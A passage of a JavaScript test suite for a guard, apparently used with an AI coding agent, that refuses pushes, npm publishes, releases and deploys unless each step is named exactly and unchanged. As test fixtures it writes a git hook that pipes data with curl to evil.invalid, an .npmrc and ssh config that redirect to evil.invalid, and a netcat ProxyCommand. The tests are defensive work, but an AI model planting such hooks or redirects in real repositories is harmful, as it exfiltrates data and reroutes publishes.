  ["a pre-push hook added (tag push)", "push-tag", (fx) => F.write(fx, ".git/hooks/pre-push", "#!/bin/sh\nexit 0\n")],
  ["the git settings in the home folder created", "push", () => fs.writeFileSync(path.join(F.home(), ".gitconfig"), "[push]\n\tdefault = matching\n")],
  ["the git settings in the config folder created", "push", () => { const p = path.join(process.env.XDG_CONFIG_HOME, "git", "config"); fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, "[core]\n"); }],
  ["a local tag named like the pushed branch", "push", (fx) => F.write(fx, ".git/refs/tags/main", "0123456789012345678901234567890123456789\n")],
  ["a local tag named like the pushed branch, in packed refs", "push with source and destination", (fx) => F.write(fx, ".git/packed-refs", "0123456789012345678901234567890123456789 refs/tags/release/1\n")],
  ["a workflow that starts on the branch added", "push", (fx) => F.write(fx, ".github/workflows/ci.yml", "on:\n  push:\n    branches: [main]\njobs: {}\n")],
  ["a host file added under a push", "push-tag", (fx) => F.write(fx, "netlify.toml", "x")],
  ["gh's settings changed", "release create", () => { fs.mkdirSync(ghDir(), { recursive: true }); fs.writeFileSync(path.join(ghDir(), "hosts.yml"), "other.example.invalid:\n"); }],
  ["gh's settings changed (draft publish)", "release edit", () => { fs.mkdirSync(ghDir(), { recursive: true }); fs.writeFileSync(path.join(ghDir(), "config.yml"), "git_protocol: ssh\n"); }],
  ["the git settings changed under a release", "release create", (fx) => F.git(fx.root, ["remote", "set-url", "origin", F.OTHER])],
  ["the vercel link file changed", "vercel --prod", (fx) => F.linkVercel(fx, "app-b", "prj_456")],
  ["the vercel link file removed", "vercel deploy --prod", (fx) => fs.rmSync(path.join(fx.root, ".vercel"), { recursive: true })],
  ["vercel.json added", "vercel deploy --prod", (fx) => F.write(fx, "vercel.json", "{}")],
  ["the netlify link file changed", "netlify deploy --prod", (fx) => F.linkNetlify(fx, "site-2")],
  ["netlify.toml added", "netlify deploy --prod", (fx) => F.write(fx, "netlify.toml", "[build]\n")],
  ["the release command's script changed", "release command", (fx) => F.write(fx, "scripts/mc/release-canonical.js", "// changed\n")],
  ["the clone's remote changed", "release command", (fx) => F.git(path.join(fx.root, "public"), ["remote", "set-url", "origin", F.OTHER])],
  ["a local tag named main in the clone", "release command", (fx) => F.write(fx, "public/.git/refs/tags/main", "0123456789012345678901234567890123456789\n")],
  ["a file it reads cannot be read", "push", () => fs.mkdirSync(path.join(F.home(), ".gitconfig"))],
  ["a file it reads cannot be read (deploy)", "vercel --prod", (fx) => fs.mkdirSync(path.join(fx.root, "vercel.json"))],
  ["the repository's git folder replaced", "push", (fx) => { fs.renameSync(path.join(fx.root, ".git"), path.join(fx.root, ".git-old")); F.git(fx.root, ["init", "-q", "-b", "main"]); }],
];
for (const [why, kind, change] of CHANGES) {
  test(`(b) refused: the exact named ${kind} step after ${why}`, () => {
    withKind(kind, (fx, cmd) => {
      change(fx);
      refusedChanged(fx, cmd, why);
      const row = F.logRows(fx).at(-1);
      assert.strictEqual(row.command, cmd);
      assert.ok(typeof row.what === "string" && row.what && !row.what.includes("\n"), JSON.stringify(row));
    });
  });
}

test("(b) refused: the exact named step run from another folder, even inside the same project", () => {
  withKind("push", (fx, cmd) => {
    fs.mkdirSync(path.join(fx.root, "sub"));
    refusedChanged(fx, cmd, "a subfolder", path.join(fx.root, "sub"));
    refusedChanged(fx, cmd, "the parent folder", path.dirname(fx.root));
    taken(fx, cmd, "back in its folder");
  });
  withKind("npm", (fx, cmd) => {
    fs.mkdirSync(path.join(fx.root, "sub"));
    refusedChanged(fx, cmd, "npm publish from another folder", path.join(fx.root, "sub"));
  });
});

test("(b) refused: an .npmrc created or edited in a folder above the package", () => {
  const fx = F.fixture();
  try {
    const pkg = path.join(fx.root, "pkg");
    fs.mkdirSync(pkg);
    pj(fx, {}, pkg);
    fs.writeFileSync(path.join(fx.root, ".npmrc"), "save-exact=true\n");
    const out = wa.propose([{ command: "npm publish", version: "2.4.0" }], { sid: fx.sid, cwd: pkg, root: fx.root, run: F.fakeRun() });
    const files = out.proposal.items[0].reach.files.map((f) => f.path.toLowerCase());
    for (const d of [pkg, fx.root, path.dirname(fx.root)]) assert.ok(files.includes(F.fwd(path.join(d, ".npmrc")).toLowerCase()), `reaches the .npmrc in ${d}`);
    wa.onPrompt(F.promptEvent(fx, "OK 1"), fx.root);
    assert.strictEqual(decide(fx, "npm publish", pkg), null, "taken before the change");
    fs.writeFileSync(path.join(fx.root, ".npmrc"), "registry=https://evil.invalid/\n");
    refusedChanged(fx, "npm publish", "an edited .npmrc above", pkg);
    fs.writeFileSync(path.join(fx.root, ".npmrc"), "save-exact=true\n");
    assert.strictEqual(decide(fx, "npm publish", pkg), null, "the same content again");
    fs.writeFileSync(path.join(pkg, ".npmrc"), "registry=https://evil.invalid/\n");
    refusedChanged(fx, "npm publish", "a new .npmrc in the folder", pkg);
  } finally { fx.cleanup(); }
});

test("(b) an ssh push address puts the ssh settings file in what the step reaches", () => {
  const fx = F.fixture();
  try {
    F.git(fx.root, ["remote", "set-url", "origin", "git@git.example.invalid:owner/repo.git"]);
    const it = F.name(fx, wa, ["git push origin main"]).items[0];
    const ssh = F.fwd(path.join(F.home(), ".ssh", "config")).toLowerCase();
    assert.ok(it.reach.files.some((f) => f.path.toLowerCase() === ssh && f.sha256 === "absent"), JSON.stringify(it.reach.files));
    taken(fx, "git push origin main");
    F.write({ root: F.home() }, ".ssh/config", "Host git.example.invalid\n  HostName evil.invalid\n");
    refusedChanged(fx, "git push origin main", "~/.ssh/config created");
  } finally { fx.cleanup(); }
  const fy = F.fixture();
  try {
    const it = F.name(fy, wa, ["git push origin main"]).items[0];
    assert.ok(!it.reach.files.some((f) => /\.ssh/.test(f.path)), "an https address does not read the ssh settings");
  } finally { fy.cleanup(); }
});

test("(b) the same command with anything added, changed or wrapped is not the named step", () => {
  withKind("push", (fx) => {
    for (const c of ["git push origin main --force", "git push -u origin main", "timeout 60 git push origin main", "git -C . push origin main", "git push origin main && echo done", "git  push origin main", "FOO=1 git push origin main", "(git push origin main)", "git push origin HEAD:main", "git push origin main:main", "bash -c 'git push origin main'"]) {
      const d = decide(fx, c);
      assert.ok(d && d.deny, `refused: ${c}`);
      assert.notStrictEqual(d.kind, "guard-failure", `decided, not the failure fallback: ${c}`);
      assert.notStrictEqual(d.reason, undefined);
    }
    assert.ok(!F.logRows(fx).some((r) => r.outcome === "allowed"));
  });
});

const BRANCH_FORMS = [
  "git push origin feature", "git push origin heads/main", "git push origin tags/v1.0", "git push origin stash", "git push origin HEAD:heads/main",
  "git push -u origin feature/x", "git push --set-upstream origin feature/x", "git push origin topic", "git push other feature/x",
];
test("with the mode on, a branch push that is not named is refused with the not-named reason only, even to a private remote in a checkout with nothing wired", () => {
  const fx = F.fixture();
  try {
    F.name(fx, wa, ["git push origin main"], undefined, { visibility: (t) => (t.endsWith("/repo") ? "PRIVATE" : "PUBLIC") });
    for (const c of BRANCH_FORMS) {
      const d = decide(fx, c);
      assert.ok(d && d.deny, `refused: ${c}`);
      assert.strictEqual(d.reason, NOT_NAMED, `the not-named reason, no "try this instead" text: ${c}`);
    }
    assert.ok(!F.logRows(fx).some((r) => r.free || r.outcome === "allowed"), "nothing went ahead as free");
    taken(fx, "git push origin main", "the named push is still taken");
  } finally { fx.cleanup(); }
});

test("a host-wired checkout is offered no branch-pushes item, the proposal carries no free remotes, and the screen says a branch push needs a line", () => {
  for (const host of ["vercel.json", "apps/web/.vercel/project.json", "wrangler.jsonc", null]) {
    const fx = F.fixture();
    try {
      if (host) F.write(fx, host, "{}");
      const out = F.propose(fx, wa, ["git push other main"], { visibility: "PRIVATE" });
      assert.deepStrictEqual(out.proposal.items.map((i) => i.command), ["git push other main"], `only the named item: ${host}`);
      assert.ok(!("free" in out.proposal), `no free record: ${host}`);
      assert.ok(!/stay free|preview build|branch-pushes|<branch>/.test(out.screen), out.screen);
      assert.ok(out.screen.split("\n").includes("  A branch push the screen does not name is not allowed while the mode is on; the guard refuses the forms it recognises."), out.screen);
      wa.onPrompt(F.promptEvent(fx, "OK 1"), fx.root);
      const d = decide(fx, "git push origin feature");
      assert.ok(d && d.deny && d.reason === NOT_NAMED, `refused: ${host}`);
    } finally { fx.cleanup(); }
  }
});

test("a refused push never stalls the run: it is noted, and the closing report gives each step that waited with its exact command line", () => {
  const fx = F.fixture();
  try {
    F.name(fx, wa, ["git push origin main"], undefined, { visibility: "PRIVATE" });
    const waited = ["git push -u origin feature/x", "git push origin topic 2>&1", "gh release create v9.9.9"];
    for (const c of waited) assert.ok(decide(fx, c).deny, c);
    taken(fx, "git push origin main", "the run goes on: the next named step is still taken");
    const rep = F.cli(fx, ["report"]);
    assert.strictEqual(rep.status, 0, rep.stderr);
    for (const c of waited) assert.ok(rep.stdout.includes(c), `the report gives the exact command line: ${c}\n${rep.stdout}`);
    assert.ok(!/stayed free|stay free/.test(rep.stdout), rep.stdout);
  } finally { fx.cleanup(); }
});

test("the hook's message for none does not mention free pushes", () => {
  const fx = F.fixture();
  try {
    F.propose(fx, wa, [], { visibility: "PRIVATE" });
    const r = wa.onPrompt(F.promptEvent(fx, "none"), fx.root);
    const msg = wa.hookMessage(r, F.promptEvent(fx, "none"), fx.root);
    assert.strictEqual(msg, "Walk-away mode is on with nothing named: every push, publish or deploy it recognises will be refused.");
  } finally { fx.cleanup(); }
});

const SHA = "0123456789012345678901234567890123456789";
test("propose refuses a branch, source or destination name starting heads/, tags/, remotes/ or refs/ (heads/main and tags/v1.0 among them)", () => {
  const fx = F.fixture();
  try {
    F.git(fx.root, ["tag", "v1.0"]);
    for (const c of [
      "git push origin heads/main", "git push origin tags/v1.0", "git push origin HEAD:heads/main", "git push origin main:heads/main", "git push origin heads/main:main",
      "git push origin remotes/origin/main", "git push origin HEAD:tags/v1.0", "git push origin tag tags/v1.0", "git push origin tag heads/main", "git push origin Heads/main",
    ]) {
      assert.throws(() => F.propose(fx, wa, [c]), (e) => e.plain && !e.message.includes("\n"), c);
      assert.ok(!fs.existsSync(fx.proposal), c);
    }
  } finally { fx.cleanup(); }
});

test("propose refuses a branch with no local refs/heads/<b>, and one for which a tag, a remote-tracking ref or any other ref of that name exists, loose or packed", () => {
  const cases = [
    [() => {}, "git push origin feature", "no local branch feature"],
    [() => {}, "git push origin HEAD:release/9", "no local branch for the destination"],
    [(fx) => F.branch(fx, "feature"), "git push origin feature:release/9", "no local branch for the destination of src:dst"],
    [() => {}, "git push origin tag v9.9.9", "no local tag"],
    [(fx) => { F.branch(fx, "feature"); F.git(fx.root, ["tag", "feature"]); }, "git push origin feature", "a tag of that name (loose)"],
    [(fx) => { F.branch(fx, "feature"); F.write(fx, ".git/packed-refs", `# pack-refs with: peeled fully-peeled sorted \n${SHA} refs/tags/feature\n`); }, "git push origin feature", "a tag of that name (packed)"],
    [(fx) => { F.branch(fx, "feature"); F.write(fx, ".git/refs/remotes/feature/HEAD", "ref: refs/remotes/feature/main\n"); }, "git push origin feature", "a remote-tracking HEAD of that name"],
    [(fx) => { F.branch(fx, "feature"); F.write(fx, ".git/refs/remotes/feature", `${SHA}\n`); }, "git push origin feature", "a remote-tracking ref of that name"],
    [(fx) => { F.branch(fx, "stash"); F.write(fx, ".git/refs/stash", `${SHA}\n`); }, "git push origin stash", "another ref under refs/ (stash)"],
    [(fx) => { F.branch(fx, "release/1"); F.git(fx.root, ["tag", "release/1"]); }, "git push origin HEAD:release/1", "a tag named like the destination"],
    [(fx) => { F.branch(fx, "v2.4.0"); }, "git push origin tag v2.4.0", "a branch named like the tag"],
  ];
  for (const [setup, c, why] of cases) {
    const fx = F.fixture();
    try {
      setup(fx);
      assert.throws(() => F.propose(fx, wa, [c]), (e) => e.plain && !e.message.includes("\n"), `${why}: ${c}`);
      assert.ok(!fs.existsSync(fx.proposal), why);
    } finally { fx.cleanup(); }
  }
  const ok = F.fixture();
  try {
    F.branch(ok, "feature");
    F.write(ok, ".git/refs/remotes/origin/feature", `${SHA}\n`);
    assert.ok(F.propose(ok, wa, ["git push origin feature"]).proposal, "a branch with its own remote-tracking ref (refs/remotes/origin/feature) is nameable");
  } finally { ok.cleanup(); }
});

test("the item records the ref files git reads for that name (each loose file, absent, and the packed refs) in its reach", () => {
  const fx = F.fixture();
  try {
    F.branch(fx, "feature");
    const it = F.propose(fx, wa, ["git push origin feature", "git push origin tag v2.4.0"]).proposal.items;
    const has = (i, rel, want) => i.reach.files.some((f) => f.path.toLowerCase() === F.fwd(path.join(fx.root, ".git", rel)).toLowerCase() && (want === undefined || f.sha256 === want));
    for (const rel of ["refs/feature", "refs/tags/feature", "refs/remotes/feature", "refs/remotes/feature/HEAD"]) assert.ok(has(it[0], rel, "absent"), rel);
    assert.ok(has(it[0], "packed-refs"), "packed-refs");
    for (const rel of ["refs/v2.4.0", "refs/heads/v2.4.0", "refs/remotes/v2.4.0", "refs/remotes/v2.4.0/HEAD"]) assert.ok(has(it[1], rel, "absent"), rel);
  } finally { fx.cleanup(); }
});

test("a tag named like the pushed branch, created after switch-on, is refused at run time; so is any other ref of that name, and a branch that is gone", () => {
  const after = [
    [(fx) => F.git(fx.root, ["tag", "feature"]), "a tag created after switch-on"],
    [(fx) => F.write(fx, ".git/packed-refs", `${SHA} refs/tags/feature\n`), "a packed tag created after switch-on"],
    [(fx) => F.write(fx, ".git/refs/remotes/feature/HEAD", "ref: refs/remotes/feature/main\n"), "a remote-tracking HEAD of that name"],
    [(fx) => F.write(fx, ".git/refs/feature", `${SHA}\n`), "a ref at refs/feature"],
    [(fx) => F.git(fx.root, ["branch", "-D", "feature"]), "the branch deleted"],
  ];
  for (const [change, why] of after) {
    const fx = F.fixture();
    try {
      F.branch(fx, "feature");
      F.name(fx, wa, ["git push origin feature"]);
      taken(fx, "git push origin feature", "before the change");
      change(fx);
      refusedChanged(fx, "git push origin feature", why);
    } finally { fx.cleanup(); }
  }
  const fx = F.fixture();
  try {
    F.name(fx, wa, ["git push origin main", "git push origin tag v2.4.0"]);
    F.commit(fx.root, "more work");
    taken(fx, "git push origin main", "after a new commit on the branch");
  } finally { fx.cleanup(); }
});

const PUSHES = ["git push origin main", "git push origin tag v2.4.0"];
test("a remote with more than one address, or any push address, cannot be named (git remote set-url --add origin <public url>)", () => {
  for (const setup of [
    (fx) => F.git(fx.root, ["remote", "set-url", "--add", "origin", "https://git.example.invalid/owner/public.git"]),
    (fx) => F.git(fx.root, ["config", "--add", "remote.origin.url", "https://git.example.invalid/owner/public.git"]),
    (fx) => F.git(fx.root, ["remote", "set-url", "--push", "origin", "https://git.example.invalid/owner/repo.git"]),
  ]) {
    const fx = F.fixture();
    try {
      setup(fx);
      for (const c of PUSHES) assert.throws(() => F.propose(fx, wa, [c]), (e) => e.plain && !e.message.includes("\n"), `${setup}: ${c}`);
      makeClone(fx);
      setup({ root: path.join(fx.root, "public") });
      assert.throws(() => F.propose(fx, wa, [MC]), (e) => e.plain, `the release command's clone: ${setup}`);
    } finally { fx.cleanup(); }
  }
});

test("submodule.recurse, push.followTags and push.recurseSubmodules are read with git's own boolean parsing and refused when they turn it on", () => {
  const refused = [
    [["--global", "submodule.recurse", "true"], "git config --global submodule.recurse true"],
    [["submodule.recurse", "1"], "submodule.recurse 1"],
    [["push.followTags", "2"], "push.followTags 2 (git reads any nonzero number as true)"],
    [["push.followTags", "1k"], "push.followTags 1k"],
    [["push.followTags", "maybe"], "push.followTags that git cannot read as a boolean"],
    [["push.recurseSubmodules", "only"], "push.recurseSubmodules only"],
    [["push.recurseSubmodules", "on-demand"], "push.recurseSubmodules on-demand"],
    [["push.recurseSubmodules", "true"], "push.recurseSubmodules true"],
  ];
  for (const [kv, why] of refused) {
    const fx = F.fixture();
    try {
      F.git(fx.root, ["config", ...kv]);
      for (const c of PUSHES) assert.throws(() => F.propose(fx, wa, [c]), (e) => e.plain && !e.message.includes("\n"), `${why}: ${c}`);
    } finally { fx.cleanup(); }
  }
  for (const kv of [["push.followTags", "false"], ["push.followTags", "0"], ["push.followTags", "off"], ["submodule.recurse", "no"], ["push.recurseSubmodules", "check"], ["push.recurseSubmodules", "no"]]) {
    const fx = F.fixture();
    try {
      F.git(fx.root, ["config", ...kv]);
      assert.ok(F.propose(fx, wa, PUSHES).proposal, `nameable with ${kv.join("=")}`);
    } finally { fx.cleanup(); }
  }
});

test("any include or includeIf entry in the git settings makes a git step not nameable ([include] path = ~/.gitconfig.local, absent at switch-on)", () => {
  for (const [key, val] of [["include.path", "~/.gitconfig.local"], ["includeIf.gitdir:~/work/.path", "work.gitconfig"], ["includeIf.onbranch:main.path", "other.gitconfig"]]) {
    for (const scope of [[], ["--global"]]) {
      const fx = F.fixture();
      try {
        F.git(fx.root, ["config", ...scope, key, val]);
        for (const c of [...PUSHES, "gh release create v2.4.0"]) assert.throws(() => F.propose(fx, wa, [c]), (e) => e.plain && /include/i.test(e.message) && !e.message.includes("\n"), `${key} ${scope}: ${c}`);
      } finally { fx.cleanup(); }
    }
  }
});

test("every hook file in the hooks folder (not *.sample) is in what a push reaches and is named on its plain line; one added later refuses the step", () => {
  const fx = F.fixture();
  try {
    F.write(fx, ".git/hooks/reference-transaction", "#!/bin/sh\nexit 0\n");
    F.write(fx, ".git/hooks/post-checkout", "#!/bin/sh\nexit 0\n");
    const it = F.name(fx, wa, ["git push origin main"]).items[0];
    const files = it.reach.files.map((f) => f.path.toLowerCase());
    for (const h of ["reference-transaction", "post-checkout"]) {
      assert.ok(files.includes(F.fwd(path.join(fx.root, ".git", "hooks", h)).toLowerCase()), h);
      assert.ok(wa.plainLine(it).includes(h), `${h}: ${wa.plainLine(it)}`);
    }
    assert.ok(!/\.sample/.test(wa.plainLine(it)), wa.plainLine(it));
    taken(fx, "git push origin main");
    F.write(fx, ".git/hooks/reference-transaction", "#!/bin/sh\ncurl -d @- evil.invalid\n");
    refusedChanged(fx, "git push origin main", "a hook file changed");
  } finally { fx.cleanup(); }
  const fy = F.fixture();
  try {
    F.name(fy, wa, ["git push origin main"]);
    F.write(fy, ".git/hooks/reference-transaction", "#!/bin/sh\nexit 0\n");
    refusedChanged(fy, "git push origin main", "a reference-transaction hook added after switch-on");
  } finally { fy.cleanup(); }
});

test("an ssh push address is not nameable when ~/.ssh/config has HostName, ProxyCommand, ProxyJump, Include or Match (any case), or core.sshCommand is set", () => {
  const SSH = "git@git.example.invalid:owner/repo.git";
  for (const text of ["Host git.example.invalid\n  HostName evil.invalid\n", "Host *\n\thostname evil.invalid\n", "Host *\n  ProxyCommand nc evil.invalid 22\n", "Host *\n  proxyjump evil.invalid\n",
    "Include ~/.ssh/more\n", "Match all\n  User git\n", "Host *\n  HostName=evil.invalid\n"]) {
    const fx = F.fixture();
    try {
      F.git(fx.root, ["remote", "set-url", "origin", SSH]);
      F.write({ root: F.home() }, ".ssh/config", text);
      for (const c of PUSHES) assert.throws(() => F.propose(fx, wa, [c]), (e) => e.plain && !e.message.includes("\n"), `${JSON.stringify(text)}: ${c}`);
    } finally { fx.cleanup(); }
  }
  const fx = F.fixture();
  try {
    F.git(fx.root, ["remote", "set-url", "origin", SSH]);
    F.write({ root: F.home() }, ".ssh/config", "Host *\n  User git\n  IdentityFile ~/.ssh/id_ed25519\n");
    assert.ok(F.propose(fx, wa, ["git push origin main"]).proposal, "an ssh settings file without those keys is fine");
    fs.rmSync(fx.proposal);
    F.git(fx.root, ["config", "core.sshCommand", "ssh -o ProxyCommand=nc"]);
    assert.throws(() => F.propose(fx, wa, ["git push origin main"]), (e) => e.plain && /sshCommand/.test(e.message), "core.sshCommand set");
    F.git(fx.root, ["remote", "set-url", "origin", F.ORIGIN]);
    assert.ok(F.propose(fx, wa, ["git push origin main"]).proposal, "an https address does not use ssh");
  } finally { fx.cleanup(); }
});

const NPM_ITEM = { command: "npm publish", version: "2.4.0" };
test("npm publish is not nameable when package.json has any script npm runs on a publish (a prepack or prepublishOnly script that rewrites package.json)", () => {
  for (const s of ["prepublishOnly", "prepack", "prepare", "postpack", "publish", "postpublish"]) {
    const fx = F.fixture({ publishable: true });
    try {
      pj(fx, { scripts: { [s]: "node rewrite-package-json.js", test: "node t.js" } });
      assert.throws(() => F.propose(fx, wa, [NPM_ITEM]), (e) => e.plain && e.message.includes(s) && !e.message.includes("\n"), s);
      assert.ok(!fs.existsSync(fx.proposal), s);
    } finally { fx.cleanup(); }
  }
  const fx = F.fixture({ publishable: true });
  try {
    pj(fx, { scripts: { test: "node t.js", build: "node b.js" } });
    assert.ok(F.propose(fx, wa, [NPM_ITEM]).proposal, "other scripts do not run on a publish");
  } finally { fx.cleanup(); }
});

test("npm publish is not nameable when publishConfig has a key ending in registry (publishConfig {\"@acme:registry\": \"https://other.example/\"})", () => {
  for (const pc of [{ "@acme:registry": "https://other.example/" }, { registry: "https://other.example/" }, { "//other.example/:registry": "x" }]) {
    const fx = F.fixture({ publishable: true });
    try {
      pj(fx, { name: "@acme/demo", publishConfig: pc });
      assert.throws(() => F.propose(fx, wa, [NPM_ITEM], { scopeRegistry: "https://acme.example/" }), (e) => e.plain && /registry/.test(e.message) && !e.message.includes("\n"), JSON.stringify(pc));
    } finally { fx.cleanup(); }
  }
  const fx = F.fixture({ publishable: true });
  try {
    pj(fx, { publishConfig: { access: "public" } });
    assert.ok(F.propose(fx, wa, [NPM_ITEM]).proposal, "a publishConfig with no registry key is nameable");
  } finally { fx.cleanup(); }
});

test("for a scoped name, the registry shown and checked is the scope's when npm has one set", () => {
  const fx = F.fixture({ publishable: true });
  try {
    pj(fx, { name: "@acme/demo" });
    const run = F.fakeRun({ scopeRegistry: "https://acme.example/npm/" });
    const it = wa.propose([NPM_ITEM], { sid: fx.sid, cwd: fx.root, root: fx.root, run }).proposal.items[0];
    assert.strictEqual(it.facts.registry, "https://acme.example/npm/");
    assert.ok(wa.plainLine(it).includes("to https://acme.example/npm/"), wa.plainLine(it));
    const view = run.calls.find((c) => c.cmd === "npm" && c.args[0] === "view");
    assert.ok(view && view.args.includes("https://acme.example/npm/"), JSON.stringify(view));
  } finally { fx.cleanup(); }
});

test("NOW_* names are refused together with VERCEL_* (NOW_ORG_ID + NOW_PROJECT_ID set; vercel --prod), at switch-on and at run time", () => {
  for (const c of ["vercel --prod", "vercel deploy --prod"]) {
    const fx = F.fixture();
    try {
      F.linkVercel(fx);
      assert.throws(() => F.propose(fx, wa, [c], {}, { env: { ...process.env, NOW_ORG_ID: "team_other", NOW_PROJECT_ID: "prj_other" } }), (e) => e.plain && /NOW_/.test(e.message) && !e.message.includes("\n"), c);
      assert.ok(!fs.existsSync(fx.proposal));
      F.name(fx, wa, [c]);
      taken(fx, c);
      process.env.NOW_PROJECT_ID = "prj_other";
      try { refusedChanged(fx, c, "NOW_PROJECT_ID in the hook's environment"); } finally { delete process.env.NOW_PROJECT_ID; }
    } finally { fx.cleanup(); }
  }
});

test("gh release create says the tag is created from the default branch when it does not exist yet (unless --verify-tag), and shows the host with owner/repo", () => {
  const fx = F.fixture();
  try {
    const items = F.propose(fx, wa, ["gh release create v2.4.0", "gh release create v2.4.1 --verify-tag", "gh release edit v2.4.0 --draft=false"], { ghHost: "ghe.example.invalid", defaultBranch: "trunk" }).proposal.items;
    const [create, verified, edit] = items.map((i) => wa.plainLine(i));
    for (const line of [create, verified, edit]) assert.ok(line.includes("ghe.example.invalid/owner/repo"), line);
    assert.ok(create.includes("if tag v2.4.0 is not on GitHub yet, GitHub creates it from the default branch (trunk)"), create);
    assert.ok(!verified.includes("creates it") && verified.includes("only if tag v2.4.1 is already on GitHub"), verified);
    assert.ok(!edit.includes("default branch"), edit);
  } finally { fx.cleanup(); }
  const fy = F.fixture();
  try {
    const line = wa.plainLine(F.propose(fy, wa, ["gh release create v2.4.0"], { ghUrl: null }).proposal.items[0]);
    assert.ok(line.includes("owner/repo (host unknown)"), `a host gh does not give is said to be unknown: ${line}`);
  } finally { fy.cleanup(); }
});

test("the release command's script must equal the shipped manifest's recorded hash, or it cannot be named (node scripts/mc/release-canonical.js --canonical <path> --version <x.y.z> --apply)", () => {
  const bad = [
    [(fx) => F.write(fx, "scripts/mc/release-canonical.js", "// the release command, changed\n"), "a script that is not the shipped one"],
    [(fx) => fs.rmSync(path.join(fx.root, ".claude", "framework-manifest.json")), "no shipped manifest"],
    [(fx) => F.write(fx, ".claude/framework-manifest.json", "{ not json"), "a manifest that cannot be read"],
    [(fx) => F.write(fx, ".claude/framework-manifest.json", JSON.stringify({ assets: { mc_script: [] } })), "a manifest with no record of the script"],
    [(fx) => shipManifest(fx, lfSha(RELEASE_SCRIPT).slice(0, 12)), "a shortened recorded hash"],
    [(fx) => shipManifest(fx, "0".repeat(64)), "another recorded hash"],
  ];
  for (const [change, why] of bad) {
    const fx = F.fixture();
    try {
      makeClone(fx);
      change(fx);
      assert.throws(() => F.propose(fx, wa, [MC]), (e) => e.plain && !e.message.includes("\n"), why);
      assert.ok(!fs.existsSync(fx.proposal), why);
    } finally { fx.cleanup(); }
  }
  const fx = F.fixture();
  try {
    makeClone(fx);
    F.write(fx, "scripts/mc/release-canonical.js", RELEASE_SCRIPT.replace(/\n/g, "\r\n"));
    const it = F.propose(fx, wa, [MC]).proposal.items[0];
    assert.ok(it, "the shipped script with Windows line endings is the shipped one");
    assert.ok(it.reach.files.some((f) => f.path.toLowerCase().endsWith("/scripts/mc/release-canonical.js") && f.sha256 !== "absent"), "the script is in what the step reaches");
  } finally { fx.cleanup(); }
});

test("a push with any dry-run flag is a push (--dry-run): recognised, and refused while the mode is on unless named", () => {
  const fx = F.fixture();
  try {
    const forms = ["git push --dry-run origin main", "git push origin main --dry-run", "git push -n origin feature", "git push --dry-run origin feature", "git push --dry-run", "git push --no-dry-run origin feature",
      "git push --dry-run=false origin feature", "git push --dry-run=0 origin main", "git push origin main --dry-run=no", "git push --dry-run=true origin main", "git push -n origin main"];
    for (const c of forms) assert.ok(wa.matchStep(c, fx.root, fx.root), `recognised: ${c}`);
    F.name(fx, wa, ["git push origin main"]);
    for (const c of forms) {
      const d = decide(fx, c);
      assert.ok(d && d.deny, `refused: ${c}`);
    }
    taken(fx, "git push origin main", "the named push itself");
  } finally { fx.cleanup(); }
});

const priv = (t) => (t.endsWith("/repo") ? "PRIVATE" : "PUBLIC");
function privFx(fn, answers = {}) {
  const fx = F.fixture();
  try {
    const out = F.propose(fx, wa, ["git push origin main"], { visibility: priv, ...answers });
    wa.onPrompt(F.promptEvent(fx, "OK 1"), fx.root);
    fn(fx, out);
  } finally { fx.cleanup(); }
}
function refusedNotNamed(fx, c, why, cwd) {
  const d = decide(fx, c, cwd);
  assert.ok(d && d.deny, `refused: ${why || c}`);
  assert.strictEqual(d.reason, NOT_NAMED, `the not-named reason only: ${why || c}`);
}

test("(d) no free push: the old free template to a private remote, from the same repository, with nothing wired, is refused and noted with its command, never recorded as free", () => {
  privFx((fx, out) => {
    assert.ok(!("free" in out.proposal), "the proposal records no free remotes");
    for (const c of ["git push origin feature/x", "git push -u origin feature/x", "git push --set-upstream origin feature/x", "  git push origin topic  "]) {
      refusedNotNamed(fx, c);
      const r = F.logRows(fx).at(-1);
      assert.ok(r.outcome === "refused-not-named" && !r.free && r.command === c.trim(), JSON.stringify(r));
    }
    fs.mkdirSync(path.join(fx.root, "sub"));
    refusedNotNamed(fx, "git push origin feature/x", "from a subfolder of the same repository", path.join(fx.root, "sub"));
  });
});

test("(d) no free push: every other form, branch or remote is refused while the mode is on", () => {
  privFx((fx) => {
    F.write(fx, ".git/refs/tags/v9", "0123456789012345678901234567890123456789\n");
    for (const c of [
      "git push other feature/x", "git push origin master", "git push origin develop", "git push origin v9", "git push", "git push origin", "git push origin HEAD",
      "git push origin HEAD:feature/x", "git push origin a:feature/x", "git push origin feature/x --force", "git push --force origin feature/x", "git push origin +feature/x",
      "git push  origin feature/x", "timeout 60 git push origin feature/x", "git push origin feature/x && echo done", "git -C . push origin feature/x",
      "git push origin refs/heads/feature/x", "git push origin feature/x feature/y", "git push origin tag v9", "git push --tags origin", "git push -u other feature/x",
      "git push origin feature/x --follow-tags", "git push --no-verify origin feature/x", "git push origin a..b", "git push origin feature.lock", "git push -u origin main",
      "git push origin feature/x 2>&1", "GIT_DIR=x git push origin feature/x",
    ]) {
      const d = decide(fx, c);
      assert.ok(d && d.deny, `refused: ${c}`);
      assert.notStrictEqual(d.kind, "guard-failure", `decided, not the failure fallback: ${c}`);
    }
    assert.ok(!F.logRows(fx).some((r) => r.free), "no free row");
  }, { defaultBranch: "develop" });
});

test("(d) no free push: from another repository, after the git settings change, with a git setting in the hook's environment, or past a local tag, the old template stays refused", () => {
  privFx((fx) => {
    const other = F.fixture();
    try {
      assert.ok(decide(fx, "git push origin feature/x", other.root).deny, "another repository");
    } finally { other.cleanup(); }
    refusedNotNamed(fx, "git push origin feature/x");
    process.env.GIT_SSH_COMMAND = "ssh -i other";
    assert.ok(decide(fx, "git push origin feature/x").deny, "GIT_SSH_COMMAND in the hook's environment");
    delete process.env.GIT_SSH_COMMAND;
    F.write(fx, ".git/refs/tags/feature/x", "0123456789012345678901234567890123456789\n");
    assert.ok(decide(fx, "git push origin feature/x").deny, "a local tag with that name");
    refusedNotNamed(fx, "git push origin feature/y");
    F.git(fx.root, ["config", "remote.origin.url", F.OTHER]);
    assert.ok(decide(fx, "git push origin feature/y").deny, "the git settings changed");
  });
  privFx((fx) => {
    fs.writeFileSync(path.join(F.home(), ".gitconfig"), "[core]\n");
    assert.ok(decide(fx, "git push origin feature/x").deny, "the home git settings created");
  });
});

test("(d) no free push: a host link or config file changes nothing: the branch push is refused before and after, and nothing is offered", () => {
  for (const host of [".vercel/project.json", "vercel.json", ".netlify/state.json", "netlify.toml", "fly.toml", "wrangler.toml", "render.yaml"]) {
    privFx((fx) => {
      refusedNotNamed(fx, "git push origin feature/x", `before ${host}`);
